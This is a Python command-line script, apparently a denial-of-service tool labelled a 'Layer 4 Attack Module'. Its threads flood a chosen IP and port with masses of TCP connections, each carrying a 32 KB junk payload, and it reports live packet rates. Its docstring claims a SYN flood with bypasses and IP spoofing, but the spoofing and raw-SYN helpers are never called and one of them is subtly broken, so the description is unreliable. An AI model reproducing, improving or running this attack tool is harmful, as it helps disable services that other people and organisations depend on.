#!/usr/bin/env python3
"""
Layer 4 Attack Module - TCP SYN Flood with Bypasses
"""
import socket
import threading
import time
import random
import argparse
import struct
import sys

class Layer4Attack:
    def __init__(self, target, port, threads, duration):
        self.target = target
        self.port = int(port)
        self.threads = int(threads)
        self.duration = self.parse_duration(duration)
        self.running = True
        self.packets_sent = 0
        
    def parse_duration(self, duration_str):
        """Parses duration in seconds"""
        if duration_str.endswith('s'):
            return int(duration_str[:-1])
        elif duration_str.endswith('m'):
            return int(duration_str[:-1]) * 60
        elif duration_str.endswith('h'):
            return int(duration_str[:-1]) * 3600
        else:
            return int(duration_str)
    
    def generate_random_ip(self):
        """Generates random IP for spoofing"""
        return f"{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}"
    
    def create_syn_packet(self, src_ip, src_port):
        """Creates SYN packet"""
        # Simplified TCP header
        tcp_header = struct.pack('!HHLLBBHHH',
            src_port,           # Source port
            self.port,          # Destination port
            random.randint(1, 2**32),  # Sequence number
            0,                  # ACK number
            5 << 4,            # Data offset
            0x02,              # SYN flag
            8192,              # Window size
            0,                 # Checksum
            0                  # Urgent pointer
        )
        return tcp_header
    
    def attack_thread(self):
        """Layer 4 Attack Thread - Extremely Aggressive"""
        end_time = time.time() + self.duration
        addr = (self.target, self.port)
        payload = b'A' * 32768

        while self.running and time.time() < end_time:
            sockets = []
            try:
                for _ in range(10000): # Extreme batch size for 2M+ packets
                    try:
                        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                        sock.settimeout(0.01)
                        sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
                        try:
                            sock.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
                        except Exception:
                            pass
                        sock.connect(addr)
                        sock.sendall(payload)
                        self.packets_sent += 1
                        sockets.append(sock)
                    except Exception:
                        try:
                            sock.close()
                        except Exception:
                            pass
                for s in sockets:
                    try:
                        s.close()
                    except Exception:
                        pass
            except Exception:
                pass
            finally:
                for s in sockets:
                    try:
                        s.close()
                    except Exception:
                        pass
    
    def start(self):
        """Launches the attack"""
        print(f"[*] Launching Layer 4 Attack on {self.target}:{self.port}")
        print(f"[*] Threads: {self.threads}")
        print(f"[*] Duration: {self.duration}s")
        print("[*] Attack in progress...")
        
        threads = []
        for i in range(self.threads):
            t = threading.Thread(target=self.attack_thread)
            t.daemon = True
            t.start()
            threads.append(t)
        
        start_time = time.time()
        try:
            while self.running and time.time() < start_time + self.duration:
                time.sleep(1)
                elapsed = time.time() - start_time
                rate = self.packets_sent / elapsed if elapsed > 0 else 0
                remaining = self.duration - elapsed
                sys.stdout.write(f"\r\033[96m[*]\033[0m Attack Running | \033[93mPackets: {self.packets_sent}\033[0m | \033[92mRate: {rate:.2f} p/s\033[0m | \033[91mTime: {remaining:.0f}s\033[0m   ")
                sys.stdout.flush()
        except KeyboardInterrupt:
            pass
            
        self.running = False
        
        for t in threads:
            t.join(timeout=1)
        
        print(f"\n[*] Attack finished!")
        print(f"[*] Total packets sent: {self.packets_sent}")

if __name__ == "__main__":
    parser = argparse.ArgumentParser(description='Layer 4 Attack')
    parser.add_argument('--target', required=True, help='Target IP')
    parser.add_argument('--port', required=True, help='Port')
    parser.add_argument('--threads', required=True, help='Number of threads')
    parser.add_argument('--duration', required=True, help='Duration (e.g., 60s)')
    
    args = parser.parse_args()
    
    attack = Layer4Attack(args.target, args.port, args.threads, args.duration)
    attack.start()
